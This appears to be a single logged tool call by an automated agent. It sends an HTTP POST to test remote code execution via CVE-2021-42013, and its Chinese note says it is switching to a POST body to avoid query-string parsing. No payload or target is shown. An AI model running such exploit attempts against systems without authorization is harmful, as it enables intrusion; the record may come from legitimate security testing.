# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 改用POST+body传命令避免查询字符串解析问题

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, expect 200 with uid if RCE works","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"no","keyword":"uid","method":"POST","redirect-times":0,"show-request":"yes","timeout":10},"human_readable_thought":"改用POST+body传命令避免查询字符串解析问题","identifier":"cve_2021_42013_rce_post_echo_id","next_movements":[]}
```

